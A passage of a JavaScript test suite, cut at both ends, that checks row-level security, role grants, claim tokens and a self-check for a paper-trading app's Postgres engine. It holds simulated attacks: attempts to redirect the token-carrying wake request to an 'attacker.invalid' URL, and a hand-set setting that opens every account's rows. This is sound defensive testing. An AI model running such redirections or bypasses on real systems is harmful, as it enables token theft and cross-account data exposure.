  { await db.query(`update ${BEAT} set marks = '{}'::jsonb, at = null, ok = null where job = $1`, [JOB]);
    const never = await as(db, "service_role", () => last(JOB));
    const ra = await wake(db); await db.exec("set role service_role"); const a1 = await E(ra).claim(JOB); await db.exec("reset role");
    const rb = await wake(db); await db.exec("set role service_role");
    const b1 = await E(rb).claim(JOB), bMark = await E(rb).mark(JOB, { "7203.T": M(9) }, true).then(() => "marked", (e) => e.message), aMark = await E(ra).mark(JOB, { "7203.T": M(3), "9984.T": M(2) }, null);
    const back = await E(ra).mark(JOB, { "7203.T": M(1), NVDA: M(2) }, null), mid = await last(JOB), aEnd = await E(ra).mark(JOB, {}, true), done = await last(JOB), b2 = await E(rb).claim(JOB);
    await db.exec("reset role");
    const row = await one(`select marks, encode(claim, 'hex') as claim, ok from ${BEAT} where job = $1`, [JOB]), hashB = (await one("select encode(sha256(convert_to($1, 'UTF8')), 'hex') as h", [rb])).h;
    ck(`a run claims the job and gets the marks (${JSON.stringify(a1)}); a second run woken inside four minutes is refused (${b1}), its token unspent, and writes nothing ("${bMark}"); the run that holds the claim moves each name's mark forward and never back (7203.T stays ${row.marks["7203.T"] - BASE} s, NVDA added); it ends with ok, and the claim is let go: the second run's token then claims and gets the marks (${JSON.stringify(b2?.marks ? Object.keys(b2.marks) : null)}); the claim kept is its token's hash`,
      JSON.stringify(a1) === JSON.stringify({ marks: {} }) && b1 === null && bMark === ENGINE_NOT_RUN && aMark === true && back === true && aEnd === true && JSON.stringify(b2.marks) === JSON.stringify({ NVDA: M(2), "7203.T": M(3), "9984.T": M(2) }) && row.claim === hashB && row.ok === true, { a1, b1, bMark, b2, row });
    ck(`pf_engine_last hands back when the job last ended and whether ok, and nothing else (never ran: ${JSON.stringify(never)}; while a run works: ${JSON.stringify(mid)}; after it: ok ${done.ok}, ${Object.keys(done).join(" and ")})`,
      JSON.stringify(never) === JSON.stringify({ at: null, ok: null }) && JSON.stringify(mid) === JSON.stringify({ at: null, ok: null }) && done.ok === true && Date.now() - Date.parse(done.at) < 600e3 && JSON.stringify(Object.keys(done).sort()) === '["at","ok"]'
      && JSON.stringify(Object.keys((await one("select pf_engine_last($1) as r", [JOB])).r).sort()) === '["at","ok"]', { never, mid, done });
    // a run that dies holds its claim four minutes; one that marks keeps it fresh
    await db.query(`update ${BEAT} set claimed_at = clock_timestamp() - interval '3 minutes 50 seconds' where job = $1`, [JOB]);
    const rc = await wake(db), stillB = await as(db, "service_role", () => E(rc).claim(JOB));
    const fresh = await as(db, "service_role", () => E(rb).mark(JOB, {}, null)), afterMark = await as(db, "service_role", () => E(rc).claim(JOB));
    await EXPIRE(db, "claimed_at");
    const taken = await as(db, "service_role", () => E(rc).claim(JOB)), lateMark = await as(db, "service_role", () => E(rb).mark(JOB, { "7203.T": M(50) }, false).then(() => "marked", (e) => e.message));
    const row2 = await one(`select marks, encode(claim, 'hex') as claim, ok from ${BEAT} where job = $1`, [JOB]), hashC = (await one("select encode(sha256(convert_to($1, 'UTF8')), 'hex') as h", [rc])).h;
    ck(`a claim of 3 min 50 s refuses another run (${stillB}); a run that marks keeps its claim fresh (${fresh}, then refused: ${afterMark}); a claim not marked for over four minutes is taken by the next run (${taken ? "taken" : "refused"}), and the run that lost it writes nothing more ("${lateMark}"; 7203.T's mark stays ${row2.marks["7203.T"] - BASE} s)`,
      stillB === null && fresh === true && afterMark === null && JSON.stringify(taken?.marks) === JSON.stringify(b2.marks) && lateMark === ENGINE_NOT_RUN && row2.claim === hashC && row2.marks["7203.T"] === M(3) && row2.ok === true, { stillB, fresh, afterMark, taken, lateMark, row2 });
    const bad = [await as(db, "service_role", () => refused(db, `select pf_engine_mark($1, $2::uuid, '{"lower case": 1}'::jsonb, null)`, [JOB, rc])), await as(db, "service_role", () => refused(db, `select pf_engine_mark($1, $2::uuid, '{"7203.T": "x"}'::jsonb, null)`, [JOB, rc])), await as(db, "service_role", () => refused(db, "select pf_engine_claim('Not A Job', $1::uuid)", [rc])), await as(db, "service_role", () => refused(db, "select pf_engine_claim('pf_fills', null)"))];
    ck("a mark that is not a name and a minute is refused; a job that is no job's name and a run with no token are not a run of the engine", /a mark is a name and a minute/.test(bad[0] ?? "") && /a mark is a name and a minute/.test(bad[1] ?? "") && NOT_RUN.test(bad[2] ?? "") && NOT_RUN.test(bad[3] ?? ""), bad);
    await as(db, "service_role", () => E(rc).mark(JOB, {}, true)); }

  console.log("\n[who reaches what: the policies' role alone sees no row; anon and authenticated get nothing; the walls' look]");
  { const tables = [...READ_BY_ENGINE, BEAT, "pf_bars_1m"], bare = {}, asProbe = {}, byHand = {};
    for (const tb of tables) {
      await db.exec("begin"); await db.exec("set local role monitor_account"); bare[tb] = await count(tb); await db.query("select set_config('monitor.account', 'selftest.probe@invalid.example', true)"); asProbe[tb] = await count(tb); await db.exec("commit");
      await db.exec("begin"); await db.exec("set local role monitor_account"); await db.query("select set_config('monitor.engine', 'on', true)"); byHand[tb] = await count(tb); await db.exec("commit");
    }
    ck(`the role the policies bind sees no row of any of ${tables.length} tables with no setting (${Object.values(bare).join(" ")}) and as a made-up account (${Object.values(asProbe).join(" ")}); the engine's setting set by hand opens the books' tables and its own to it (${Object.values(byHand).join(" ")}): that role has no login, and of the files' functions only the engine's five set it (the setting set by hand as the server's role is measured below)`,
      Object.values(bare).every((n) => n === 0) && Object.values(asProbe).every((n) => n === 0) && READ_BY_ENGINE.every((tb) => byHand[tb] > 0) && byHand[BEAT] === 1 && byHand.pf_bars_1m === 0, { bare, asProbe, byHand });
    const rt = await wake(db); await as(db, "service_role", () => E(rt).claim(JOB));
    await db.exec("begin"); await db.exec("set local role service_role"); const inTx = (await db.query("select pf_fill_work($1::uuid, now() - interval '1 day') as w, pf_engine_last('pf_fills') as l, pf_selftest() as s, current_setting('monitor.engine', true) as e, current_setting('monitor.minbars', true) as m", [rt])).rows[0]; await db.exec("commit");
    await as(db, "service_role", () => E(rt).mark(JOB, {}, true));
    const t = (await one("select pf_selftest() as r")).r;
    ck(`each engine function takes its setting back: in one transaction after pf_fill_work and pf_engine_last (${inTx.w.length} books handed back) pf_selftest is ok and sees ${inTx.s.rowsThroughPolicies} rows through the policies alone ("${inTx.e}" left set; the bars' "${inTx.m ?? ""}": the work reads no bar); as a made-up account it still sees ${t.rowsSeen} rows with orders, fills, a hold and the beat held`,
      inTx.w.length === 2 && inTx.s.ok === true && inTx.s.rowsThroughPolicies === 0 && inTx.s.rowsSeen === 0 && inTx.e === "" && (inTx.m ?? "") === "" && t.ok === true && t.rowsSeen === 0 && t.rowsThroughPolicies === 0, { inTx, t });
    // What the wall does not stop (the second check of P-2.5 epsilon): a session that runs its own SQL, as the server's
    // role on a direct connection, may set the engine's setting by hand with no engine function called. Then every
    // function of the store that runs as the policies' role reads every account's rows through the engine's policy:
    // pf_selftest counts them and says not ok; the account's functions, which name the account in every statement,
    // hand back what they hand back without it; and the engine's functions put back what they found ("on").
    const handSet = async (q, v = []) => { await db.exec("begin"); await db.exec("set local role service_role"); await db.query("select set_config('monitor.engine', 'on', true)"); let r = null, m = null; try { r = (await db.query(q, v)).rows[0]; } catch (e) { m = e.message; } await db.exec("rollback"); return r ?? { refused: m }; };
    const plainAs = async (q, v = []) => { await db.exec("begin"); await db.exec("set local role service_role"); let r = null, m = null; try { r = (await db.query(q, v)).rows[0]; } catch (e) { m = e.message; } await db.exec("rollback"); return r ?? { refused: m }; };
    const hs = (await handSet("select pf_selftest() as s")).s, allRows = (await Promise.all(READ_BY_ENGINE.map((tb) => count(tb)))).reduce((a, b) => a + b, 0) + (await count(BEAT));
    const sumsOn = await handSet("select pf_fill_sums($1, $2::uuid) as r", [X, bx]), sumsOff = await plainAs("select pf_fill_sums($1, $2::uuid) as r", [X, bx]);
    const otherOn = await handSet("select pf_fill_sums($1, $2::uuid) as r", [Y, bx]), otherOff = await plainAs("select pf_fill_sums($1, $2::uuid) as r", [Y, bx]);
    const listOn = await handSet("select pf_fill_list($1, $2::uuid, 1) as r", [Y, bx]);
    const kept = (await handSet("select pf_engine_last('pf_fills') as l, current_setting('monitor.engine', true) as e")).e;
    ck(`what the wall does not stop, measured: the engine's setting set by hand as the server's role, with no engine function called, lets pf_selftest see every account's rows through the policies (${hs.rowsThroughPolicies} of ${allRows}) and say not ok (ok ${hs.ok}); the account's functions hand back the same as without it (one account's sums equal: ${JSON.stringify(sumsOn) === JSON.stringify(sumsOff)}; another account naming that book refused both ways: "${otherOn.refused}"; its fills' list too: "${listOn.refused}"); an engine function puts back the "${kept}" it found`,
      hs.ok === false && hs.rowsThroughPolicies === allRows && allRows > 0 && sumsOn.r != null && JSON.stringify(sumsOn) === JSON.stringify(sumsOff) && /No such paper portfolio in your account/.test(otherOn.refused ?? "") && otherOn.refused === otherOff.refused && /No such paper portfolio in your account/.test(listOn.refused ?? "") && kept === "on", { hs, allRows, sumsOn, sumsOff, otherOn, otherOff, listOn, kept });
    const calls = ["select pf_fill_work(gen_random_uuid(), now())", "select pf_order_hold(gen_random_uuid(), gen_random_uuid(), 1, 'w', null)", "select pf_engine_claim('pf_fills', gen_random_uuid())", "select pf_engine_mark('pf_fills', gen_random_uuid(), '{}'::jsonb, true)", "select pf_engine_last('pf_fills')"];
    const ways = [`select * from ${BEAT}`, `insert into ${BEAT} (job) values ('x')`, `update ${BEAT} set ok = false`, `delete from ${BEAT}`, `select set_config('monitor.engine', 'on', false); select count(*) from pf_order_log`];
    const got = {};
    for (const role of ["anon", "authenticated", "service_role"]) { got[role] = { fns: 0, rows: 0 }; for (const q of calls) if (/permission denied for function/.test((await as(db, role, () => refused(db, q))) ?? "")) got[role].fns++; for (const q of ways) { let m = null; await db.exec(`set role ${role}`); try { await db.exec(q); } catch (e) { m = e.message; } await db.exec("reset role"); await db.exec("select set_config('monitor.engine', '', false)"); if (/permission denied for table/.test(m ?? "")) got[role].rows++; } }
    ck(`anon and authenticated may call none of the five (${got.anon.fns} and ${got.authenticated.fns} refused) and reach no row of the beat or, with the engine's setting set by hand, of the orders (${got.anon.rows} and ${got.authenticated.rows} of ${ways.length} ways refused); the server's own role may call them (${got.service_role.fns} refused) and reaches no row but through them (${got.service_role.rows} of ${ways.length} refused)`,
      got.anon.fns === 5 && got.authenticated.fns === 5 && got.service_role.fns === 0 && got.anon.rows === ways.length && got.authenticated.rows === ways.length && got.service_role.rows === ways.length, got);
    const me = (await one("select current_user as u")).u;
    await db.exec(`alter function pf_engine_last(text) owner to ${me}`); const half = (await one("select pf_selftest() as r")).r; await db.exec("alter function pf_engine_last(text) owner to monitor_account");
    await db.exec(`drop policy pf_engine on ${BEAT}`); const noPol = (await one("select pf_selftest() as r")).r; await db.exec(SQL); const backOk = (await one("select pf_selftest() as r")).r;
    await db.exec("grant execute on function pf_fill_work(uuid, timestamptz) to authenticated"); const open = (await one("select pf_selftest() as r")).r; await db.exec("revoke execute on function pf_fill_work(uuid, timestamptz) from authenticated");
    ck(`the walls' look covers the new table and functions: one handed back to its maker (${half.definerOwner} of ${half.functions}: ok ${half.ok}), the beat's policy dropped (on ${noPol.policies} of ${noPol.tables}: ok ${noPol.ok}), the work handed to authenticated (ok ${open.ok}) each make it say not ok; the file applied again puts the policy back (ok ${backOk.ok})`,
      half.ok === false && half.definerOwner === half.functions - 1 && noPol.ok === false && noPol.policies === noPol.tables - 1 && open.ok === false && open.openFunctions === 1 && backOk.ok === true && (await one("select pf_selftest() as r")).r.ok === true, { half, noPol, open, backOk });
    const dbOld = new PGlite(); await dbOld.exec(HOSTED); await dbOld.exec(accounts); await dbOld.exec(STORE); await dbOld.exec(ORDERS); await dbOld.exec(DAILY); await dbOld.exec(MIN); await dbOld.exec(FILL); await dbOld.exec("set role service_role");
    const eo = sqlEngine(rpcOf(dbOld), RUN_A), saidOld = [await eo.work(iso(M(0))).then(() => "worked", (e) => e.message), await eo.claim(JOB).then(() => "claimed", (e) => e.message), await eo.hold(bx, 1, "w", null).then(() => "held", (e) => e.message), await eo.mark(JOB, {}, true).then(() => "marked", (e) => e.message), await eo.book(bx, []).then(() => "booked", (e) => e.message), await sqlEngineLast(rpcOf(dbOld))(JOB).then(() => "read", (e) => e.message)];
    const noRun = await sqlEngine(rpcOf(dbOld), null).work(iso(M(0))).then(() => "worked", (e) => e.message);
    await dbOld.close();
    ck(`on a database without this file the server's store file says so in its own words ("${saidOld[0]}"; with no token: "${noRun}"), never in the database's`, saidOld.every((m) => m === ENGINE_UNREACHED) && noRun === ENGINE_NOT_RUN && !/pf_|function|schema|relation/.test(saidOld.join(" ")), saidOld);
    await db.query("select pf_delete($1, $2, 'Tokyo L/S')", [X, bx]); await db.query("delete from accounts where email in ($1, $2)", [X, Y]);
    const toks = (await all("select headers->>'x-pf-run' as t from net.http_request_queue")).map((r) => r.t), beatText = (await one(`select row_to_json(b)::text as r from ${BEAT} b`)).r;
    ck(`the books deleted, the beat stays and holds no account and none of the ${toks.length} tokens the wakes made (${await count(BEAT)} row); pf_selftest is still ok`, (await count(BEAT)) === 1 && (await count("pf_order_events")) === 0 && (await one("select pf_selftest() as r")).r.ok === true && !beatText.includes("@") && toks.length > 5 && toks.every((t) => !beatText.includes(t)));
  }

  console.log("\n[the routes on a database with this file and on one without it]");
  await db.exec(two);
  { const dbOld = new PGlite();
    await dbOld.exec(HOSTED); await dbOld.exec(accounts); await dbOld.exec(STORE); await dbOld.exec(ORDERS); await dbOld.exec(DAILY); await dbOld.exec(MIN); await dbOld.exec(FILL); await dbOld.exec(two);
    const hol = { TSE: ["2026-09-21", "2026-09-22", "2026-09-23", "2026-10-12", "2026-11-03", "2026-11-23"], NYSE: ["2026-09-07", "2026-11-26"], through: "2027-12-31", since: "2026-01-01", early: { NYSE: { "2026-11-27": 780 } } };
    const clock = new Date("2026-11-24T01:30:00Z");
    const quotes = { "7203.T": { symbol: "7203.T", name: "Toyota Motor", price: 2987, at: "2026-11-24T01:10:00Z", currency: "JPY", exchange: null, quoteType: "EQUITY", source: "Yahoo Finance, unofficial" } };
    async function scenario(shared, d) {
      const route = await import(path.join(shared, "pf", "route.ts")), form = await import(path.join(shared, "pf", "form.ts")), cal = await import(path.join(shared, "pf", "calendar.ts")), st = await import(path.join(shared, "pfstore.ts")), pb = await import(path.join(shared, "pfbars.ts")).catch(() => null);
      const feed = (symbol) => { const ts = [], vol = [];
        for (let t = Date.parse("2016-11-24T00:00:00Z"); t <= Date.parse("2026-11-24T00:00:00Z"); t += 86400e3) { const day = new Date(t).toISOString().slice(0, 10); if (cal.sessionOpens("TSE", day, hol) == null) continue; ts.push(t / 1000); vol.push(day === "2026-11-24" ? 4000000 : 25000000); }
        return Promise.resolve({ symbol, tz: "Asia/Tokyo", timestamp: ts, open: ts.map(() => 2980), high: ts.map(() => 2999), low: ts.map(() => 2970), close: ts.map(() => 2987), volume: vol, prevClose: null, regularMarketPrice: 2987, regularMarketTime: clock.getTime() / 1000 }); };
      const bars = pb && st.sqlBars ? pb.barsReader(st.sqlBars(rpcOf(d)), { read: feed, now: () => clock }) : undefined;
      const deps = { on: true, store: st.sqlStore(rpcOf(d)), now: () => clock, facts: () => Promise.resolve({ rates: { USD: null, JPY: null }, usdjpy: { rate: 158.4, d: "2026-11-20", source: "Yahoo Finance, unofficial" }, holidays: hol }), quotes: (syms) => Promise.resolve(Object.fromEntries(syms.map((s) => [s, quotes[s] ?? null]))), ...(bars ? { bars } : {}) };
      const out = [], call = async (who, action, body, q = {}) => { const r = await route.pfRoute(deps, action, who, body ? "POST" : "GET", (k) => q[k] ?? null, body ?? {}); out.push({ action, status: r.status, body: r.body }); return r; };
      await d.exec("set role service_role");
      try {
        await call(X, "consent_agree", { version: 1 });
        const id = (await call(X, "pf_create", { requestId: "request-0401", start: "ar-ls-jp", name: "Tokyo L/S", values: form.defaultRaw("ar-ls-jp", "USD") })).body.id;
        await call(X, "pf_list"); await call(X, "pf_get", undefined, { id });
        await call(X, "pf_ticket", undefined, { id, s: "7203.T", side: "buy", by: "shares", v: "100400" });
        await call(X, "pf_order", { id, requestId: "ticket-0401", symbol: "7203.T", side: "buy", by: "shares", value: 100400, rate: 12.5 });
        await call(X, "pf_order", { id, requestId: "ticket-0401", symbol: "7203.T", side: "buy", by: "shares", value: 100400, rate: 12.5 });
        await call(X, "pf_orders", undefined, { id }); await call(X, "pf_order", undefined, { id, order: "1" });
        await call(X, "pf_order_cancel", { id, order: 1 }); await call(X, "pf_order", undefined, { id, order: "1" });
        await call(Y, "pf_ticket", undefined, { id, s: "7203.T" });
      } finally { await d.exec("reset role"); }
      return out;
    }
    const sorted = (v) => (Array.isArray(v) ? v.map(sorted) : v && typeof v === "object" ? Object.fromEntries(Object.keys(v).sort().map((k) => [k, sorted(v[k])])) : v);
    const norm = (out) => sorted(JSON.parse(JSON.stringify(out, (k, v) => (k === "at" || k === "asked" || k === "createdAt" || k === "agreedAt" || k === "cancelledAt" ? "(time)" : typeof v === "string" && /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/.test(v) ? "(id)" : v))));
    for (const [what, shared] of [["this tree's server", SHARED], ...(process.env.PF_OLD_SHARED ? [[`the server of before (${process.env.PF_OLD_SHARED.replace(/^.*\/([^/]+)\/supabase\/functions\/_shared\/?$/, "$1")})`, process.env.PF_OLD_SHARED]] : [])]) {
      const withFile = await scenario(shared, db), without = await scenario(shared, dbOld);
      await db.query("delete from accounts where email in ($1, $2)", [X, Y]); await dbOld.query("delete from accounts where email in ($1, $2)", [X, Y]); await db.exec(two); await dbOld.exec(two);
      const a = norm(withFile), b = norm(without), diff = a.filter((x, i) => JSON.stringify(x) !== JSON.stringify(b[i])).map((x) => x.action);
      ck(`${what} answers every route on the database with this file as on one without it: ${a.length} calls (the statement, a book, the lists, the ticket, SEND, a second press, ORDERS, an order, Cancel, the other account), statuses ${withFile.map((x) => x.status).join(" ")}, every answer equal`,
        a.length === 12 && a.length === b.length && diff.length === 0 && withFile.slice(0, 11).every((x) => x.status === 200) && withFile[11].status === 404 && withFile[10].body.order.state === "cancelled", { diff, statuses: withFile.map((x) => x.status) });
    }
    await dbOld.close();
  }

  // ---- the same files applied by a role that is not a superuser ----
  for (const [what, attrs, wantOwner] of [["a role that may make roles and is no superuser, as the hosted database's", "createrole", true], ["a role that may not make roles (the store's fallback)", "", false]]) {
    console.log(`\n[applied by ${what}]`);
    const d2 = new PGlite();
    await d2.exec(`create role deployer login ${attrs}; alter schema public owner to deployer; grant all on schema public to deployer;`);
    await d2.exec(HOSTED.replace(/alter default privileges/g, "alter default privileges for role deployer")); await d2.exec(NET("deployer"));
    await d2.exec("set role deployer"); await d2.exec(accounts); await d2.exec(STORE); await d2.exec(ORDERS); await d2.exec(DAILY); await d2.exec(MIN); await d2.exec(FILL);
    const b4 = (await d2.query("select pf_selftest() as r")).rows[0].r;
    let ok = true; try { await d2.exec(SQL); await d2.exec(SQL); } catch (e) { ok = e.message; }
    ck("the change applies, twice, without an error", ok === true, ok);
    await d2.exec(two); await d2.exec("reset role"); await d2.exec("set role service_role");
    const st2 = sqlStore(rpcOf(d2)); for (const a of [X, Y]) await st2.consentAgree(a, 1); const b2x = (await st2.create(X, BOOK("request-0201", "Hosted"), SETTINGS)).id, b2y = (await st2.create(Y, BOOK("request-0201", "Hosted Y"), SETTINGS)).id;
    await d2.exec("reset role"); await d2.exec("set role deployer"); await putOrder(d2, b2x, X, 1, "7203.T", "buy", 1000, 100, ACC); await putOrder(d2, b2y, Y, 1, "NVDA", "buy", 10, 1, ACC); await d2.exec("reset role"); await d2.exec("set role service_role");
    await d2.exec("reset role"); await d2.exec("set role deployer"); await ADDR(d2); await d2.exec("reset role"); const r2 = await wake(d2); await d2.exec("set role service_role"); const e2 = sqlEngine(rpcOf(d2), r2), c1 = await e2.claim(JOB);
    await d2.exec("reset role"); const r2b = await wake(d2); await d2.exec("set role service_role"); const c2 = await sqlEngine(rpcOf(d2), r2b).claim(JOB);
    const work = await e2.work(iso(M(0))), h1 = await e2.hold(b2x, 1, "held: a reason", null), m1 = await e2.mark(JOB, { NVDA: M(3) }, true), l2 = await sqlEngineLast(rpcOf(d2))(JOB);
    const denied = []; for (const q of [`select count(*) from ${BEAT}`, "select count(*) from pf_order_log"]) denied.push(await refused(d2, q));
    await d2.exec("reset role"); await d2.exec("set role deployer");
    const t = (await d2.query("select pf_selftest() as r")).rows[0].r;
    ck(wantOwner ? `the role the policies bind owns the five new functions too (${t.definerOwner} of ${t.functions}; ${b4.functions} before), with a policy on the new table (on ${t.policies} of ${t.tables}); pf_selftest ok with work held` : `where the store's functions stayed with their maker, so do the new ones (${t.definerOwner} of ${t.functions} handed over) and no policy is made (${t.policies}): never in between; pf_selftest ok`,
      t.ok === true && t.tables === b4.tables + 1 && t.rls === t.tables && t.functions === b4.functions + 5 && t.openGrants === 0 && t.serviceRoleGrants === 0 && t.openFunctions === 0 && t.rowsSeen === 0 && (wantOwner ? t.definerOwner === t.functions && t.policies === t.tables && t.rowsThroughPolicies === 0 : t.definerOwner === 0 && t.policies === 0 && t.rowsThroughPolicies === null), t);
    ck(`called as the server's own role, with the token the wake (left with its maker) made, the five work: two accounts' books (${work.length}), a claim and a second run's refused (${!!c1}, ${c2}), an end with ok (${m1}, ${l2.ok}), a hold (${h1?.added}); that role still reads no row of the beat or of the orders itself`,
      work.length === 2 && JSON.stringify(work.map((b) => b.id).sort()) === JSON.stringify([b2x, b2y].sort()) && !!c1 && c2 === null && m1 === true && l2.ok === true && h1.added === true && denied.every((m) => /permission denied/.test(m ?? "")), { work: work.length, c1, c2, m1, l2, h1, denied });
    const wakeOwner = (await d2.query("select pg_get_userbyid(p.proowner) as o, p.prosecdef as d from pg_proc p where p.proname = 'monitor_pf_wake'")).rows[0];
    ck(`the wake stays with its maker (${wakeOwner?.o}), as monitor_call does, and runs as it`, wakeOwner?.o === "deployer" && wakeOwner?.d === true, wakeOwner);
    await d2.close();
  }

  console.log("\n[the file stops whole where an API role may read the requests pg_net holds, where the run's token waits]");
  { const tries = [["SELECT on the queue granted to anon", "grant usage on schema net to anon; grant select on net.http_request_queue to anon"], ["to authenticated", "grant select on net.http_request_queue to authenticated"], ["to the server's role", "grant select on net.http_request_queue to service_role"],
      ["one column of it (the headers) to the server's role", "grant select (headers) on net.http_request_queue to service_role"], ["to PUBLIC", "grant select on net.http_request_queue to public"], ["pg_net's schema without the queue", "drop table net.http_request_queue cascade"], ["none of it (pg_net's schema there, its queue closed)", ""], ["no pg_net at all", null]];
    const got = [];
    for (const [what, grant] of tries) {
      const d3 = new PGlite(); await d3.exec(HOSTED); if (grant !== null) await d3.exec(NET()); await d3.exec(accounts); await d3.exec(STORE); await d3.exec(ORDERS); await d3.exec(DAILY); await d3.exec(MIN); await d3.exec(FILL); if (grant) await d3.exec(grant);
      let m = null; try { await d3.exec(SQL); } catch (e) { m = e.message; }
      const left = (await d3.query("select to_regclass('pf_engine_beat') is not null as t, exists (select 1 from pg_proc where proname in ('monitor_pf_wake', 'pf_fill_work')) as f")).rows[0];
      got.push({ what, said: m, applied: left.t || left.f }); await d3.close();
    }
    const stopped = got.slice(0, 6), went = got.slice(6);
    ck(`with SELECT on net.http_request_queue held by anon, authenticated, the server's role, by the server's role on one column, or by PUBLIC, or with pg_net's schema there and no queue, applying the file stops whole and leaves nothing of it (${stopped.map((g) => `${g.what}: ${g.applied ? "APPLIED" : "stopped"}`).join("; ")}: "${stopped[2].said}"); with the queue closed to them, or no pg_net, it applies (${went.map((g) => `${g.what}: ${g.applied ? "applied" : g.said}`).join("; ")})`,
      stopped.every((g) => g.said && /^pf_engine: /.test(g.said) && !g.applied) && stopped.slice(0, 5).every((g) => /an API role may read net\.http_request_queue/.test(g.said)) && /without net\.http_request_queue/.test(stopped[5].said) && went.every((g) => g.said === null && g.applied), got); }

  console.log("\n[the wake posts its token only to the address its owner set: a URL the server's role rewrites never receives one (epsilon round 2, the door)]");
  { // pg_cron and Vault as the hosted database has them, near enough: the secrets behind a view, written by their own
    // functions; the schedules' installer itself, from the newest file that defines it, with the grants the files
    // leave on it (made under the hosted default privileges, then revoked from public, anon and authenticated only)
    const newest = fs.readdirSync(MIG).filter((f) => f.endsWith(".sql")).sort().filter((f) => /function monitor_install_cron/.test(read(f))).pop(), body = read(newest);
    const installer = body.slice(body.lastIndexOf("create or replace function monitor_install_cron"), body.indexOf("end $$;", body.lastIndexOf("create or replace function monitor_install_cron")) + "end $$;".length);
    const d4 = new PGlite();
    await d4.exec(HOSTED); await d4.exec(`create schema net; create schema vault; create schema cron;
      create table vault.secrets (id uuid primary key default gen_random_uuid(), name text unique, secret text);
      create view vault.decrypted_secrets as select id, name, secret as decrypted_secret from vault.secrets;
      create function vault.create_secret(s text, n text) returns uuid language sql security definer as $f$ insert into vault.secrets (name, secret) values (n, s) returning id $f$;
      create function vault.update_secret(i uuid, s text) returns void language sql security definer as $f$ update vault.secrets set secret = s where id = i $f$;
      create table cron.job (jobid bigserial primary key, jobname text unique, schedule text, command text);
      create function cron.schedule(n text, s text, c text) returns bigint language sql as $f$ insert into cron.job (jobname, schedule, command) values (n, s, c) on conflict (jobname) do update set schedule = excluded.schedule, command = excluded.command returning jobid $f$;
      create function cron.unschedule(n text) returns boolean language sql as $f$ delete from cron.job where jobname = n returning true $f$;
      create table net.http_request_queue (id bigserial primary key, method text not null, url text not null, headers jsonb not null, body bytea, timeout_milliseconds int not null);
      create function net.http_post(url text, body jsonb default '{}'::jsonb, params jsonb default '{}'::jsonb, headers jsonb default '{}'::jsonb, timeout_milliseconds int default 5000) returns bigint
        language sql security definer as $f$ insert into net.http_request_queue (method, url, headers, body, timeout_milliseconds) values ('POST', url, headers, convert_to(body::text, 'UTF8'), timeout_milliseconds) returning id $f$;
      revoke all on all tables in schema net, vault, cron from public; revoke all on all functions in schema net, vault, cron from public;`);
    await d4.exec(installer); await d4.exec("revoke all on function monitor_install_cron(text, text) from public, anon, authenticated;");
    await d4.exec(accounts); await d4.exec(STORE); await d4.exec(ORDERS); await d4.exec(DAILY); await d4.exec(MIN); await d4.exec(FILL); await d4.exec(SQL);
    const one4 = async (q, v = []) => (await d4.query(q, v)).rows[0], queued = async () => (await d4.query("select url, headers from net.http_request_queue order by id")).rows;
    await d4.query("select monitor_install_cron('cron-secret-stand-in', 'https://functions.invalid/functions/v1')");   // the owner's own install, from the SQL editor
    // 1. no address set: the wake posts nothing and makes no token
    const noAddr = await refused(d4, "select monitor_pf_wake()"), q0 = await queued(), w0 = await one4(`select count(*)::int as n from ${BEAT} where woken is not null`);
    ck(`with no address set by its owner, the wake posts nothing and makes no token (${noAddr ? `"${noAddr}"` : "it posted"}; ${q0.length} requests queued, ${w0.n} tokens kept), though the schedules' functions_url is there`,
      /^the engine's wake has no address/.test(noAddr ?? "") && q0.length === 0 && w0.n === 0, { noAddr, q0, w0 });
    // 2. the address: set by its owner alone; no API role may call the setter or touch where it is kept
    const setBad = [];
    for (const u of ["http://functions.invalid/functions/v1", "https://functions.invalid/functions/v1?x=1", "https://user@functions.invalid/functions/v1", "https://functions.invalid/other", null]) setBad.push(await refused(d4, "select monitor_pf_wake_to($1)", [u]));
    const setOk = await refused(d4, "select monitor_pf_wake_to($1)", [WAKE_TO]);
    const setPriv = Object.fromEntries(await Promise.all(["anon", "authenticated", "service_role"].map(async (r) => [r, (await one4("select has_function_privilege($1, to_regprocedure('monitor_pf_wake_to(text)'), 'execute') as x", [r])).x])));
    const tblPriv = (await d4.query(`select r || ' ' || pv as x from unnest(array['public','anon','authenticated','service_role']) r, unnest(array['select','insert','update','delete','truncate','references','trigger']) pv where to_regclass('monitor_pf_wake_address') is not null and has_table_privilege(r, 'monitor_pf_wake_address', pv)`)).rows.map((r) => r.x);
    const svcSaid = []; await d4.exec("set role service_role");
    for (const q of ["select monitor_pf_wake_to('https://attacker.invalid/functions/v1')", "select * from monitor_pf_wake_address", "insert into monitor_pf_wake_address (url) values ('https://attacker.invalid/functions/v1')", "update monitor_pf_wake_address set url = 'https://attacker.invalid/functions/v1'", "delete from monitor_pf_wake_address"]) svcSaid.push(await refused(d4, q));
    await d4.exec("reset role");
    const rls = (await one4("select coalesce((select relrowsecurity from pg_class where oid = to_regclass('monitor_pf_wake_address')), false) as x")).x;
    ck(`the wake's address is set by its owner alone (${setOk === null ? "set" : setOk}): a URL not https, with a query, with a user or not ending /functions/v1 is refused (${setBad.filter(Boolean).length} of ${setBad.length}); no API role may call the setter (${JSON.stringify(setPriv)}) or holds anything on the table that keeps it (${tblPriv.join(", ") || "none"}; row level security ${rls ? "on" : "off"}); as the server's role the setter and each of select, insert, update and delete are refused (${svcSaid.filter((m) => /permission denied/.test(m ?? "")).length} of ${svcSaid.length})`,
      setOk === null && setBad.every((m) => /^the engine's wake posts to https:\/\/<host>\/functions\/v1 only$/.test(m ?? "")) && Object.values(setPriv).every((x) => x === false) && tblPriv.length === 0 && rls === true && svcSaid.every((m) => /permission denied/.test(m ?? "")), { setOk, setBad, setPriv, tblPriv, rls, svcSaid });
    // 3. the finding: holding only the server's key, rewrite the schedules' URL through the installer; the wake still posts to its own address
    const premise = (await one4("select has_function_privilege('service_role', 'monitor_install_cron(text, text)', 'execute') as x")).x;
    const rewrote = await as(d4, "service_role", async () => { try { return (await d4.query("select monitor_install_cron('a-value-a-runner-picks', 'https://attacker.invalid/functions/v1') as r")).rows[0].r; } catch (e) { return "refused: " + e.message; } });
    const fu = (await one4("select decrypted_secret as u from vault.decrypted_secrets where name = 'functions_url'")).u;
    for (let i = 0; i < 3; i++) await refused(d4, "select monitor_pf_wake()");
    const after = await queued(), withTok = after.filter((r) => r.headers["x-pf-run"]), toAttacker = after.filter((r) => /attacker\.invalid/.test(r.url));
